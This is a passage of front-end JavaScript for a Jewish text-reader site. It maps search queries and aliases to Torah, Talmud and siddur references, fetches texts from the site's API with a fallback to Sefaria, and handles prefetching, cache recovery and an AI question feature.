            const tractateKey = normalizeLibraryLookupKey(tractateRaw);
            const tractateAliases = {
                berakhot: 'Berakhot',
                berachot: 'Berakhot',
                brachot: 'Berakhot',
                niddah: 'Niddah',
            };

            const canonicalTractate = tractateAliases[tractateKey]
                || tractateRaw.split(/\s+/).map((part) => part.charAt(0).toUpperCase() + part.slice(1).toLowerCase()).join(' ');

            return [
                `${canonicalTractate} ${daf}`,
                `${canonicalTractate} ${daf}:1`,
                `Talmud ${canonicalTractate} ${daf}`,
            ];
        }

        // Liturgy searches open the siddur, the one prayer reader.
        async function findSiddurPage(query) {
            try {
                return await window.ShelahSiddur?.find(query);
            } catch {
                // The siddur's table of contents is unreachable: fall through to the text search.
                return null;
            }
        }

        function searchQuickTarget(key) {
            // Fast aliases for common book/topic lookups
            const quickMap = {
                'genesis': 'Genesis 1',
                'bereishit': 'Genesis 1',
                'exodus': 'Exodus 1',
                'shemot': 'Exodus 1',
                'leviticus': 'Leviticus 1',
                'vayikra': 'Leviticus 1',
                'numbers': 'Numbers 1',
                'bamidbar': 'Numbers 1',
                'deuteronomy': 'Deuteronomy 1',
                'devarim': 'Deuteronomy 1',
                'psalms': 'Psalms 1',
                'tehillim': 'Psalms 1',
                'proverbs': 'Proverbs 1',
                'mishlei': 'Proverbs 1',
                'siddur ashkenaz': 'Siddur Ashkenaz',
                'siddur sefard': 'Siddur Sefard',
                'birkat hamazon': 'Birkat Hamazon',
                'tafsir rasag': 'Tafsir Rasag, Genesis 1',
                'tasfir rasag': 'Tafsir Rasag, Genesis 1',
                'targum jerusalem': 'Targum Jerusalem, Genesis 1',
                'targum jerusale': 'Targum Jerusalem, Genesis 1',
                'abarbanel': 'Abarbanel on Torah, Genesis 1',
                'arbanel': 'Abarbanel on Torah, Genesis 1',
                'abarbanel on torah': 'Abarbanel on Torah, Genesis 1',
                'barentura on torah': 'Bartenura on Torah, Genesis 1',
                'bartenura on torah': 'Bartenura on Torah, Genesis 1',
                'rashi on torah': 'Rashi on Genesis 1:1',
                'ibn ezra on torah': 'Ibn Ezra on Genesis 1:1',
                'ramban on torah': 'Ramban on Genesis 1:1',
                'sforno on torah': 'Sforno on Genesis 1:1',
                'kli yakar on torah': 'Kli Yakar on Genesis 1:1',
                'jonathan sacks': 'Covenant and Conversation; Genesis; The Book of the Beginnings, Living with the Times; The Parasha',
                'jonathan sacks essays': 'The Jonathan Sacks Haggadah; Essays, The Story of Stories',
                'jonathan sacks haggadah essays': 'The Jonathan Sacks Haggadah; Essays, The Story of Stories',
                'covenant and conversation': 'Covenant and Conversation; Genesis; The Book of the Beginnings, Living with the Times; The Parasha',
                'everett fox': 'The Early Prophets, by Everett Fox, Joshua, Part I; Preparations for Conquest',
                'the early prophets by everett fox': 'The Early Prophets, by Everett Fox, Joshua, Part I; Preparations for Conquest',
                'the early prophets, by everett fox': 'The Early Prophets, by Everett Fox, Joshua, Part I; Preparations for Conquest',
                'the five books of moses by everett fox': 'The Five Books of Moses, by Everett Fox, Translator\'s Preface',
                'the five books of moses, by everett fox': 'The Five Books of Moses, by Everett Fox, Translator\'s Preface'
            };

            return Object.hasOwn(quickMap, key) ? quickMap[key] : undefined;
        }

        // Try direct lookup first (book name / direct ref).
        async function resolveDirectRef(query) {
            const hasSpecificSection = /:\d+/.test(query) || /\b\d+[ab]?\b/i.test(query) || /,/.test(query);
            const talmudCandidates = buildTalmudRefCandidates(query);
            const directCandidates = hasSpecificSection
                ? [query, ...talmudCandidates]
                : [query, ...talmudCandidates, `${query} 1`];

            const seenCandidates = new Set();
            for (const candidate of directCandidates) {
                const normalizedCandidate = String(candidate || '').trim();
                if (!normalizedCandidate) continue;
                const normalizedKey = normalizedCandidate.toLowerCase();
                if (seenCandidates.has(normalizedKey)) continue;
                seenCandidates.add(normalizedKey);

                try {
                    const r = await fetch(`/api/text/${encodeURIComponent(normalizedCandidate)}?autotranslate=0`);
                    if (!r.ok) continue;
                    const data = await r.json();
                    if (!data.error && (data.ref || data.title)) {
                        const resolvedRef = data.ref || normalizedCandidate;
                        return { type: 'text', value: resolvedRef };
                    }
                } catch {
                    // Keep searching using fallback strategy below.
                }
            }
            return null;
        }

        // Fallback to library search and pick the best textual hit.
        async function resolveLibraryHit(query) {
            const searchParams = appendMetadataFilters(new URLSearchParams({ q: query, size: '8' }));
            const searchResp = await fetch(`/api/library/search?${searchParams.toString()}`);
            if (!searchResp.ok) return null;

            const results = await searchResp.json();
            if (!Array.isArray(results) || results.length === 0) return null;

            const best = results[0];
            return best.ref ? { type: 'text', value: best.ref } : null;
        }

        async function resolveSearchTarget(query) {
            const siddurPage = await findSiddurPage(query);
            if (siddurPage) return { type: 'siddur', value: siddurPage };

            // Fast aliases for common book/topic lookups
            const quick = searchQuickTarget(normalizeSearchKey(query));
            if (quick) return { type: 'text', value: quick };

            return (await resolveDirectRef(query)) || resolveLibraryHit(query);
        }

        // A verse from the search list: its chapter, scrolled so the verse
        // sits near the top, and marked for a moment (.verse-target). "Genesis
        // 1:3" opens "Genesis 1" at segment 3; a ref without a trailing
        // segment opens as it is.
        const VERSE_TARGET_MS = 2400;

        function verseTargetOffset() {
            return Math.min(160, Math.round((window.innerHeight || 800) * 0.2));
        }

        // "Genesis 1:3" -> { chapterRef: "Genesis 1", segment: "3" }; null for a
        // ref with no single trailing segment ("Genesis 1", "Genesis 1:3-5").
        function verseInChapter(ref) {
            const match = /^([^:]*[^:\s])\s*:\s*(\d+)$/.exec(String(ref || '').replace(/\s+/g, ' ').trim());
            return match ? { chapterRef: match[1], segment: match[2] } : null;
        }

        // `options` are readText's: a link (fromRoute) keeps the verse in the
        // address bar, so a refresh or a shared link lands on it again.
        async function openVerse(ref, options = {}) {
            const verse = verseInChapter(ref);
            if (!verse) {
                await readText(ref, options);
                return;
            }
            const { chapterRef, segment } = verse;
            const anchor = { ref: getRefTrackingKey(chapterRef), segment, offset: verseTargetOffset() };
            const loading = readText(chapterRef, { ...options, wholeRef: true, restoreScroll: { view: 'text', top: 0, anchor } });
            const requestId = _readTextRequestGen;
            await loading;
            // A newer text was opened meanwhile: the verse is not on screen.
            if (requestId !== _readTextRequestGen) return;
            revealVerse(anchor);
        }

        function revealVerse(anchor) {
            const chunks = readerAnchorElements();
            const chunk = chunks.find((el) => el.dataset.textChunkRef === anchor.ref) || chunks[0];
            const row = chunk
                ? Array.from(chunk.querySelectorAll('.segment-row[data-segment]')).find((el) => el.dataset.segment === anchor.segment)
                : null;
            if (!row) return false;
            restoreReaderChunkAnchor({ ...anchor, ref: chunk.dataset.textChunkRef });
            lastOpenedVerseRow = row;
            row.classList.remove('verse-target');
            row.getBoundingClientRect(); // restart the fade when the same verse is opened twice
            row.classList.add('verse-target');
            window.setTimeout(() => row.classList.remove('verse-target'), VERSE_TARGET_MS);
            return true;
        }

        async function openSearchTarget(target, fallbackQuestion = '') {
            if (!target) return false;

            const clearSearchAfterNavigation = () => {
                suppressSuggestionMenu = true;
                hideSearchSuggestions();
                appState.suggestionItems = [];
                appState.activeSuggestionIndex = -1;
                if (searchInput) {
                    searchInput.value = '';
                    searchInput.blur();
                }
                setMobileSearchExpanded(false);
            };

            if (target.type === 'prayer') {
                await displayPrayer(target.value);
                clearSearchAfterNavigation();
                return true;
            }

            if (target.type === 'siddur') {
                await displaySiddur(target.value);
                clearSearchAfterNavigation();
                return true;
            }

            if (target.type === 'community') {
                await displayCommunity(target.value);
                clearSearchAfterNavigation();
                return true;
            }

            if (target.type === 'text') {
                await readText(target.value);
                clearSearchAfterNavigation();
                return true;
            }

            if (target.type === 'verse') {
                await openVerse(target.value);
                clearSearchAfterNavigation();
                return true;
            }

            if (target.type === 'ask') {
                await handleAiSearch(target.value || fallbackQuestion);
                return true;
            }

            return false;
        }

        // Matches static/css/ai.css's #searchForm.search-liftoff animation
        // duration (the star's 420ms shelah-warm-pulse, defined in tokens.css) --
        // a plain setTimeout rather than an 'animationend' listener because
        // prefers-reduced-motion sets `animation: none` on that rule, which
        // would never fire animationend and leave the class lingering.
        const SEARCH_LIFTOFF_MS = 420;

        // /ask retry/timeout resilience now lives in static/js/ai-service.js::askAi()
        // -- this used to be an inline
        // askWithRetry() duplicating that module. See ai-service.js's module
        // docstring for the ported behavior and the return contract.
        // Brief "liftoff" glow pulse on the search bar itself, fired in the
        // same tick as the panel opening -- a handoff moment, not a
        // sustained loader. Self-cleaning via setTimeout so the class never
        // lingers into the next search.
        function pulseSearchLiftoff() {
            if (!searchForm) return;
            searchForm.classList.remove('search-liftoff');
            // Force reflow so back-to-back searches restart the CSS
            // animation instead of the re-add being a no-op.
            searchForm.getBoundingClientRect();
            searchForm.classList.add('search-liftoff');
            setTimeout(() => searchForm.classList.remove('search-liftoff'), SEARCH_LIFTOFF_MS);
        }

        // A stale/invalid token, not a real answer failure -- clear it and
        // ask the widget for a fresh one so the *next* submit has a shot
        // at passing without the visitor doing anything (interaction-only
        // appearance means this is often invisible; Cloudflare's risk
        // engine decides, not this code).
        // The widget is in execute mode (index.html): this is the only place
        // that runs it, and only once the server has asked for a check. Two
        // asks inside the cooldown run it once, so a quick double submit can't
        // stack challenges.
        let turnstileRunAt = 0;
        const TURNSTILE_COOLDOWN_MS = 10000;
        function resetTurnstileChallenge() {
            window.__turnstileToken = '';
            const turnstileWidget = document.getElementById('turnstileWidget');
            const ts = /** @type {any} */ (window).turnstile;
            if (!ts || !turnstileWidget || Date.now() - turnstileRunAt < TURNSTILE_COOLDOWN_MS) return;
            turnstileRunAt = Date.now();
            // A challenge pops the modal up only if Cloudflare wants the visitor to interact.
            try {
                ts.reset(turnstileWidget);
                ts.execute(turnstileWidget);
            } catch { /* widget not ready yet */ }
        }

        // The panel already shows the failure on the question's turn
        // (Retry) and in its notice; these are the side effects.
        function noteAiSearchFailure(error) {
            if (error?.code === 'turnstile_required') {
                resetTurnstileChallenge();
                logReliability('ai-turnstile-required');
            } else if (error?.code === 'guest_cap_reached') {
                // Not a failure: the guest limit, which the panel's dialog explains.
                logReliability('ai-guest-cap', { reason: error.reason });
            } else if (error?.status === 401) {
                logReliability('ai-response-error', { message: 'session expired' });
            } else if (typeof error?.status === 'number') {
                // askAi() got a completed, non-ok HTTP response -- a server-side
                // failure, not a network/timeout one.
                logReliability('ai-response-error', { message: error.message || 'request failed' });
            } else {
                const isTimeout = error?.name === 'AbortError';
                logReliability('ai-network-error', { message: error?.message, timeout: isTimeout, attempts: error?.attempts || 1 });
            }
        }

        function noteAiAnswer(panel, data, question) {
            // Refresh history sidebar so the new entry appears immediately
            void loadAskHistory();
            if (data?.history_id) {
                // Only while the answer is still up: one closed while it
                // loaded gets no entry to come back to.
                if (panel.isShowingAnswer?.()) {
                    window.ShelahRouter?.pushRoute({ chat: data.history_id, ...panel.aiRoute?.() }, { exclusive: true, overlay: 'answer' });
                }
                promoteShelfAsk(question, data.history_id);
            }
            if (data?.meta?.fallback) {
                logReliability('ai-fallback-used', {
                    mode: data?.meta?.mode,
                    source_count: data?.meta?.source_count,
                });
            }
        }

        // `origin` says where the question was asked: 'bar' (the search bar, the
        // default) or 'panel' (the conversation panel's own composer, or the
        // shelf). The loading cues -- the bar's halo and status line, or the
        // panel's -- belong to that one surface only (conversation-ui.js
        // askSurface). `followUp`: a signed-out visitor's follow-up on the
        // answers on screen, not a fresh question.
        async function handleAiSearch(question, { followUp = false, origin = 'bar' } = {}) {
            const sanitizedQuestion = sanitizeQuestionInput(question);
            if (!sanitizedQuestion) return;
            question = sanitizedQuestion;

            // Modules load deferred, but this only runs from a user
            // interaction, well after they have; assert rather than assume.
            const panel = window.ShelahConversationUI;
            const surface = panel?.askSurface?.({ origin, followUp }) || 'panel';
            const onBar = surface === 'bar';

            // Kill the suggestion dropdown immediately -- it must not persist
            // while the answer is on screen.
            suppressSuggestionMenu = true;
            hideSearchSuggestions();
            // A question asked from the phone's search bar loads there, so the
            // search stays open until the answer lands (the finally below).
            if (!onBar) setMobileSearchExpanded(false);
            // A leftover chapter-grid modal (z-[110]) sits above the panel and
            // would silently block it from view if left open -- close it first.
            closeChapterGrid();

            const shownQuestion = questionWithoutQuote(question);
            if (searchInput && searchInput.value.trim() !== shownQuestion) {
                searchInput.value = shownQuestion;
            }

            // The answer is the current view while it's up (Recent, the
            // bookmark button); closing the panel restores the page's
            // (restoreShownView).
            setCurrentView('ask', question, question);
            if (onBar) {
                barAskLoading = true;
                pulseSearchLiftoff();
            }

            try {
                // From the bar the panel opens when the answer is ready; from the
                // panel it shows the question and a pending answer at once. Either
                // way the answer is the thread's first turn (conversation-ui.js
                // askFromSearch -> ai-service.js askAi). The loading cues
                // (body.search-loading, the status line) are conversation-ui's:
                // it turns them on with the pending turn and off with the answer.
                if (!panel?.askFromSearch) throw new Error('AI module unavailable');

                const data = await panel.askFromSearch(question, {
                    mode: appState.prefs.mode,
                    community: window.ShelahState?.aiCommunityLens?.(appState.prefs.community) ?? appState.prefs.community,
                    // The answer comes back in the language on screen.
                    language: getCurrentLanguage(),
                }, { followUp, surface });
                // Another question or answer replaced this one meanwhile.
                if (!data) return;
                noteAiAnswer(panel, data, question);
            } catch (error) {
                noteAiSearchFailure(error);
            } finally {
                suppressSuggestionMenu = false;
                if (onBar) {
                    barAskLoading = false;
                    setMobileSearchExpanded(false);
                }
            }
        }

        // Spelling, "text " prefix, trailing punctuation and "; subtitle" slips in a ref.
        function fallbackCleanupVariants(raw, normalizedRaw) {
            const candidates = [];
            if (normalizedRaw && normalizedRaw !== raw) {
                candidates.push(normalizedRaw);
            }

            if (/^text\s+/i.test(normalizedRaw)) {
                candidates.push(normalizedRaw.replace(/^text\s+/i, ''));
            }

            if (/\w[.;:,]\s*$/.test(normalizedRaw)) {
                candidates.push(normalizedRaw.replace(/[.;:,]\s*$/, ''));
            }

            if (normalizedRaw.includes(';')) {
                const firstPart = normalizedRaw.split(';')[0].trim();
                if (firstPart) candidates.push(firstPart);
            }

            if (/^Mishnah\s+Yom\s+Tov\b/i.test(normalizedRaw)) {
                const suffix = (/\b\d+\b/.exec(normalizedRaw) || [])[0] || '1';
                candidates.push(`Mishnah Beitzah ${suffix}`);
            }
            return candidates;
        }

        // A bare book or commentary name with no chapter: try its first section.
        function fallbackBareBookVariants(raw) {
            const candidates = [];
            const looksLikeCommentary = /on\s+torah|rashi|ramban|ibn\s+ezra|sforno|kli\s+yakar|bahya|chizkuni|midrash|targum|tosafot/i.test(raw);
            const hasSpecificSection = /:\d+/.test(raw) || /\b\d+[ab]?\b/.test(raw) || /,/.test(raw);

            if (!hasSpecificSection) {
                candidates.push(`${raw} 1`, `${raw}, Genesis 1`, `${raw}, Genesis 1:1`);
            }

            if (looksLikeCommentary && !/on\s+torah/i.test(raw)) {
                candidates.push(`${raw} on Torah, Genesis 1:1`);
            }
            return candidates;
        }

        // "Rashi on Torah" style names, which Sefaria files under the book ("Rashi on Genesis").
        function fallbackTorahCommentaryVariants(raw) {
            const candidates = [];
            const hasGenesisChapter = /Genesis\s+\d+\b/i.test(raw);
            const hasGenesisVerse = /Genesis\s+\d+:\d+/i.test(raw);
            const specialTorahCommentator = /(rashi|ramban|ibn\s+ezra|sforno|kli\s+yakar)\s+on\s+torah/i.test(raw);

            if (specialTorahCommentator) {
                let normalized = raw;
                normalized = normalized.replace(/on\s+torah,\s*Genesis\s+/i, 'on Genesis ');
                normalized = normalized.replace(/on\s+torah/i, 'on Genesis');
                candidates.push(normalized);
                if (hasGenesisChapter && !hasGenesisVerse) {
                    candidates.push(normalized.replace(/Genesis\s+(\d+)\b(?!:)/i, 'Genesis $1:1'));
                }
                if (!/Genesis\s+\d+/i.test(normalized)) {
                    candidates.push(`${normalized} 1:1`);
                }
            }

            const onTorah = /on\s+torah/i.test(raw);
            if (onTorah && !/Genesis\s+1/i.test(raw)) {
                candidates.push(`${raw}, Genesis 1:1`);
            }

            if (onTorah && hasGenesisChapter && !hasGenesisVerse) {
                candidates.push(raw.replace(/Genesis\s+(\d+)\b(?!:)/i, 'Genesis $1:1'));
            }
            return candidates;
        }

        function buildFallbackTextRefs(ref) {
            const raw = String(ref || '').trim();
            if (!raw) return [];

            const normalizedRaw = closeUpCommas(raw
                .replaceAll(/[’‘]/g, "'")
                .replaceAll(/[“”]/g, '"')
                .replace(/\s+/g, ' '))
                .trim();
            const candidates = [
                ...fallbackCleanupVariants(raw, normalizedRaw),
                ...fallbackBareBookVariants(raw),
                ...fallbackTorahCommentaryVariants(raw),
            ];

            const seen = new Set();
            return candidates.filter((candidate) => {
                const value = String(candidate || '').trim();
                if (!value) return false;
                const candidateKey = value.toLowerCase();
                if (seen.has(candidateKey)) return false;
                seen.add(candidateKey);
                return true;
            });
        }

        const textPayloadCache = new Map();
        const indexLeafRefCache = new Map();
        const indexSectionsCache = new Map();
        let textLoadServiceWorkerRecoveryAttempted = false;

        // The ?minhag= / ?vhe= / ?ven= part of an /api/text request
        // (static/js/text-versions.js; "" until that module has loaded).
        function currentTextQuery(ref) {
            return window.ShelahTextVersions?.query?.(ref) || '';
        }

        // The text on screen and the query it was fetched with, so a new
        // version pick or community reloads it only when the fetch would differ.
        let paintedText = null;

        window.ShelahReaderText = {
            reloadIfChanged() {
                if (!paintedText) return false;
                const { ref, payload, query } = paintedText;
                if (currentTextQuery(ref) !== query && appState.currentView?.type !== 'text') {
                    // Changed away from the reader (site settings on the calendar, say):
                    // forget the old text so the next open fetches it for the new choice,
                    // and do not pull the reader back to a text they left.
                    textPayloadCache.clear();
                    paintedText = null;
                    return false;
                }
                if (currentTextQuery(ref) === query) {
                    window.ShelahTextVersions?.render?.(payload);
                    return false;
                }
                textPayloadCache.clear();
                void readText(ref, { skipNavigationGrid: true });
                return true;
            },
        };

        function cacheTextPayload(ref, payload) {
            const key = String(ref || '').trim();
            if (!key || !payload || payload.error) return;
            textPayloadCache.set(key, payload);
            if (textPayloadCache.size <= 140) return;
            const firstKey = textPayloadCache.keys().next().value;
            if (firstKey) textPayloadCache.delete(firstKey);
        }

        // A /text/<ref> page can arrive with its chapter already in the HTML
        // (backend/text_ssr.py), and the payload it was built from in
        // #ssrTextPayload. Hands that payload to readText once, for the ref the
        // page was rendered for, and seeds the cache with it so nothing is
        // fetched again. Null when there is none, or it is for another ref.
        function takeServerRenderedText(requestedRef) {
            const holder = document.getElementById('ssrTextPayload');
            if (!holder) return null;
            holder.remove();
            try {
                const { requestedRef: renderedRef, payload } = JSON.parse(holder.textContent || '{}');
                if (!payload || !Array.isArray(payload.lines) || !payload.lines.length) return null;
                if (String(renderedRef || '').replace(/\s+/g, ' ').trim() !== requestedRef) return null;
                // The flat arrays /api/text also sends, rebuilt from the lines.
                payload.he = payload.lines.filter((line) => line.he).map((line) => line.he);
                payload.en = payload.lines.filter((line) => line.en).map((line) => line.en);
                cacheTextPayload(requestedRef, payload);
                cacheTextPayload(payload.ref, payload);
                return payload;
            } catch {
                return null;
            }
        }

        async function recoverFromStaleServiceWorker() {
            if (textLoadServiceWorkerRecoveryAttempted) return false;
            textLoadServiceWorkerRecoveryAttempted = true;
            if (!('serviceWorker' in navigator)) return false;

            try {
                const registrations = await navigator.serviceWorker.getRegistrations();
                await Promise.all(registrations.map((registration) => registration.unregister()));

                if ('caches' in window) {
                    const cacheKeys = await caches.keys();
                    await Promise.all(
                        cacheKeys
                            .filter((key) => key.startsWith('shelah-cache-'))
                            .map((key) => caches.delete(key))
                    );
                }

                textPayloadCache.clear();
                localStorage.removeItem('shelah-sw-v3-migrated');
                logReliability('service-worker-recovered-for-text-load');
                return true;
            } catch (/** @type {any} */ error) {
                logReliability('service-worker-recovery-failed', { message: error.message });
                return false;
            }
        }

        // ─── DIRECT SEFARIA FALLBACK ──────────────────────────────────────────
        function _flattenSefariaText(arr, path) {
            path = path || [];
            if (typeof arr === 'string') {
                const t = arr.trim();
                return t ? [{ path: path.slice(), text: t }] : [];
            }
            if (Array.isArray(arr)) {
                const result = [];
                arr.forEach((item, idx) => {
                    result.push(..._flattenSefariaText(item, path.concat(idx + 1)));
                });
                return result;
            }
            return [];
        }

        function _transformSefariaDirectResponse(raw, requestedRef) {
            if (!raw || typeof raw !== 'object') return null;
            if (raw.error) return null;
            const heLeafs = _flattenSefariaText(raw.he || []);
            // Sefaria's default English here hasn't passed the server's version
            // check (backend/text_trust.py), so this fallback shows the Hebrew only.
            const enLeafs = [];
            const byPath = (leafs) => {
                const m = {};
                leafs.forEach(l => { m[l.path.join('.')] = l.text; });
                return m;
            };
            const heMap = byPath(heLeafs);
            const enMap = byPath(enLeafs);
            const allPaths = [...new Set([...Object.keys(heMap), ...Object.keys(enMap)])]
                .sort((x, y) => Number(x > y) - Number(x < y));
            const lines = allPaths.map((p, idx) => ({
                he: heMap[p] || '',
                en: enMap[p] || '',
                segment: p || String(idx + 1),
            }));
            return {
                ref: raw.ref || requestedRef,
                title: raw.title || raw.indexTitle || String(requestedRef).split(',')[0].trim(),
                heTitle: raw.heTitle || '',
                he: heLeafs.map(l => l.text),
                en: enLeafs.map(l => l.text),
                lines,
                sections: raw.sections || [],
                sectionNames: raw.sectionNames || [],
                next: raw.next || null,
                prev: raw.prev || null,
                categories: raw.categories || [],
                authors: raw.authors || [],
                era: raw.era || '',
            };
        }

        async function _fetchFromSefariaDirectly(ref) {
            const safeRef = encodeURIComponent(String(ref || '').replace(/\s+/g, '_'));
            const url = `https://www.sefaria.org/api/texts/${safeRef}?lang=both&context=0&pad=0`;
            try {
                const resp = await fetch(url, {
                    headers: { 'Accept': 'application/json' },
                    mode: 'cors',
                });
                if (resp.status === 403) {
                    return { error: 'Sefaria service blocked (HTTP 403)', error_type: 'sefaria_blocked', he: [], en: [] };
                }
                if (!resp.ok) return null;
                const raw = await resp.json();
                return _transformSefariaDirectResponse(raw, ref);
            } catch (err) {
                // TypeError from fetch usually means CORS or network failure.
                const isCors = err instanceof TypeError;
                if (isCors) {
                    return { error: 'Cannot connect to Sefaria (CORS/network blocked)', error_type: 'cors_blocked', he: [], en: [] };
                }
                return null;
            }
        }

        // The ref as asked, then the spellings buildFallbackTextRefs suggests; six at most.
        function textFetchAttempts(requestedRef) {
            const attempts = [];
            const seenAttempts = new Set();
            [requestedRef, ...buildFallbackTextRefs(requestedRef)].forEach((candidate) => {
                const cleanCandidate = String(candidate || '').replace(/\s+/g, ' ').trim();
                if (!cleanCandidate) return;
                const key = cleanCandidate.toLowerCase();
                if (seenAttempts.has(key)) return;
                seenAttempts.add(key);
                attempts.push(cleanCandidate);
            });
            return attempts.slice(0, 6);
        }

        // The first candidate that loads ({ found }), or how the last attempt failed.
        async function tryTextCandidates(requestedRef, candidates) {
            let lastErrorPayload = { error: 'Text not found' };
            let reachedServer = false;

            for (const candidate of candidates) {
                if (textPayloadCache.has(candidate)) {
                    const cachedPayload = textPayloadCache.get(candidate);
                    cacheTextPayload(requestedRef, cachedPayload);
                    return { found: { payload: cachedPayload, resolvedRef: candidate } };
                }

                try {
                    const versionQuery = currentTextQuery(candidate);
                    const versionSuffix = versionQuery ? `&${versionQuery}` : '';
                    const resp = await regionFetch(`/api/text/${encodeURIComponent(candidate)}?autotranslate=0${versionSuffix}`);
                    const payload = await resp.json();
                    reachedServer = true;
                    if (!payload?.error) {
                        cacheTextPayload(candidate, payload);
                        cacheTextPayload(requestedRef, payload);
                        return { found: { payload, resolvedRef: candidate } };
                    }
                    lastErrorPayload = payload || lastErrorPayload;
                    // A work the site doesn't carry (backend/text_trust.py): no
                    // other spelling or source may bring it back.
                    if (payload?.error_type === 'not_available') break;
                } catch {
                    // Keep trying remaining candidates.
                }
            }
            return { lastErrorPayload, reachedServer };
        }

        // Last resort: try fetching directly from Sefaria API (browser CORS)
        async function payloadAfterTextFailure(requestedRef, lastErrorPayload, reachedServer) {
            const directPayload = await _fetchFromSefariaDirectly(requestedRef);
            if (directPayload && !directPayload.error) {
                cacheTextPayload(requestedRef, directPayload);
                return { payload: directPayload, resolvedRef: requestedRef };
            }
            // Neither our server nor Sefaria answered: that's the connection.
            if (!reachedServer) {
                return { payload: { error: 'Network error', error_type: 'network', he: [], en: [] }, resolvedRef: requestedRef };
            }
            // If the direct fetch returned a typed error (blocked/CORS), surface it.
            if (directPayload?.error_type) {
                return { payload: directPayload, resolvedRef: requestedRef };
            }

            return { payload: lastErrorPayload, resolvedRef: requestedRef };
        }

        // ─── Intent prefetch ───────────────────────────────────────────────
        // A text link starts loading when the visitor shows they mean it: a
        // mouse resting on it for TEXT_INTENT_DWELL_MS, or a finger pressing it
        // (~100 ms before the click fires). Only the server's first spelling
        // is asked for, and a failure is dropped silently: the click's own
        // load does the fallbacks and the error UI. The click waits for a
        // prefetch already on its way rather than fetching again.
        const TEXT_INTENT_DWELL_MS = 80;
        const TEXT_INTENT_SELECTOR = '.chapter-grid-item[data-ref], .chapter-grid-parasha-link[data-ref], [data-daily-ref], .library-node-open[data-ref]';
        const textPrefetches = new Map();

        function textPrefetchKey(ref) {
            return `${ref}|${currentTextQuery(ref) || ''}`;
        }

        function prefetchText(ref) {
            const requestedRef = String(ref || '').replace(/\s+/g, ' ').trim();
            if (!requestedRef || textPayloadCache.has(requestedRef)) return;
            if (navigator.connection?.saveData || window.ShelahSlowNet?.()) return;
            const key = textPrefetchKey(requestedRef);
            if (textPrefetches.has(key)) return;
            const pending = tryTextCandidates(requestedRef, [requestedRef])
                .catch(() => null)
                .finally(() => textPrefetches.delete(key));
            textPrefetches.set(key, pending);
        }

        // The ref a text link would open, or '' when it opens a picker
        // (a book's chapter grid, a tractate's daf grid) rather than a text.
        // The chapter grid's own buttons always open the text itself.
        function intentTextRef(el) {
            if (el.matches('.chapter-grid-item, .chapter-grid-parasha-link')) return el.dataset.ref;
            let ref = el.dataset.dailyRef;
            if (ref === undefined) {
                try { ref = decodeURIComponent(el.dataset.ref || ''); } catch { return ''; }
            }
            ref = ref.replace(/\s+/g, ' ').trim();
            if (!ref || shouldOpenChapterGrid(ref) || shouldOpenReferenceGrid(ref)) return '';
            return ref;
        }

        (function wireTextIntentPrefetch() {
            let dwellTimer = null;
            let dwellTarget = null;
            const cancelDwell = () => {
                clearTimeout(dwellTimer);
                dwellTimer = null;
                dwellTarget = null;
            };
            document.addEventListener('pointerover', (e) => {
                if (e.pointerType !== 'mouse') return;
                const el = /** @type {Element} */ (e.target).closest?.(TEXT_INTENT_SELECTOR);
                if (el === dwellTarget) return;
                cancelDwell();
                if (!el) return;
                dwellTarget = el;
                dwellTimer = setTimeout(() => prefetchText(intentTextRef(el)), TEXT_INTENT_DWELL_MS);
            }, { passive: true });
            document.addEventListener('pointerdown', (e) => {
                const el = /** @type {Element} */ (e.target).closest?.(TEXT_INTENT_SELECTOR);
                if (el) prefetchText(intentTextRef(el));
            }, { passive: true });
        })();

        async function fetchTextPayloadWithFallback(ref, recoveryRetry = false) {
            const requestedRef = String(ref || '').trim();
            if (!requestedRef) {
                return { payload: { error: 'Text not found' }, resolvedRef: '' };
            }

            const prefetching = textPrefetches.get(textPrefetchKey(requestedRef));
            if (prefetching) await prefetching;

            if (textPayloadCache.has(requestedRef)) {
                return { payload: textPayloadCache.get(requestedRef), resolvedRef: requestedRef };
            }

            const tried = await tryTextCandidates(requestedRef, textFetchAttempts(requestedRef));
            if (tried.found) return tried.found;
            const { lastErrorPayload, reachedServer } = tried;

            const errorMessage = String(lastErrorPayload?.error || '').toLowerCase();
            const shouldRecoverAndRetry = !recoveryRetry && (
                errorMessage.includes('offline')
                || errorMessage.includes('network')
                || errorMessage.includes('failed')
            );

            if (shouldRecoverAndRetry) {
                const recovered = await recoverFromStaleServiceWorker();
                if (recovered) {
                    return fetchTextPayloadWithFallback(requestedRef, true);
                }
            }

            // The server looked and there is no such text: Sefaria won't have
            // it either, and its failure mustn't relabel this as "blocked".
            if (lastErrorPayload?.error_type === 'not_found' || lastErrorPayload?.error_type === 'not_available') {
                return { payload: lastErrorPayload, resolvedRef: requestedRef };
            }

            return payloadAfterTextFailure(requestedRef, lastErrorPayload, reachedServer);
        }

        // ─── INLINE SEFARIA TEXT READER ───────────────────────────────────────
        // A failed text load recovers by itself (static/js/load-region.js):
        // it retries after 2s and 6s, and again as soon as the browser comes
        // back online. The Retry button stays for anything past that. Any
        // other load of the reader, or leaving it, cancels a pending retry.
        // A text that doesn't exist gets no Retry (it won't appear on one):
        // a search for it instead (audit L-4).
        function renderReaderLoadError(message, ref, options = {}, { notFound = false } = {}) {
            const readerContent = document.getElementById('readerContent');
            const regions = window.ShelahLoadRegion;
            if (!readerContent || !regions) return;
            const attempt = Number(options.loadRetryAttempt) || 0;
            const retry = (nextAttempt) => {
                if (reader.classList.contains('hidden')) return;
                void readText(ref, { ...options, loadRetryAttempt: nextAttempt });
            };
            const label = String(ref || '').replace(/\s+/g, ' ').trim();
            regions.renderRegionError(readerContent, {
                message,
                retry: notFound ? null : () => retry(0),
                actions: notFound && label ? [{
                    label: t('shell.search_for_label', { label }),
                    onClick: () => searchForReference(label),
                }] : [],
            });
            if (!notFound) regions.retryLater(readerContent, retry, { attempt });
        }

        // Puts `text` in the search box and opens its suggestions. It never
        // submits: a submit that finds no text asks the AI (a paid call).
        function searchForReference(text) {
            if (!searchInput) return;
            searchInput.value = text;
            suppressSuggestionMenu = false;
            // On a phone the box is folded away until opened.
            if (isMobileViewport()) setMobileSearchExpanded(true);
            searchInput.focus();
            searchInput.select();
        }

        // 'opened' when the ref went to a chapter or reference grid instead of the
        // text, 'stale' when a newer load took over while it asked, else 'read'.
        async function openGridInsteadOfText(normalizedRequestRef, options, myRequestId) {
            const skipNavigationGrid = Boolean(options?.skipNavigationGrid);
            if (skipNavigationGrid) return 'read';

            const chapterGridTarget = shouldOpenChapterGrid(normalizedRequestRef);
            if (chapterGridTarget) {
                openChapterGrid(chapterGridTarget.book, chapterGridTarget.chapters);
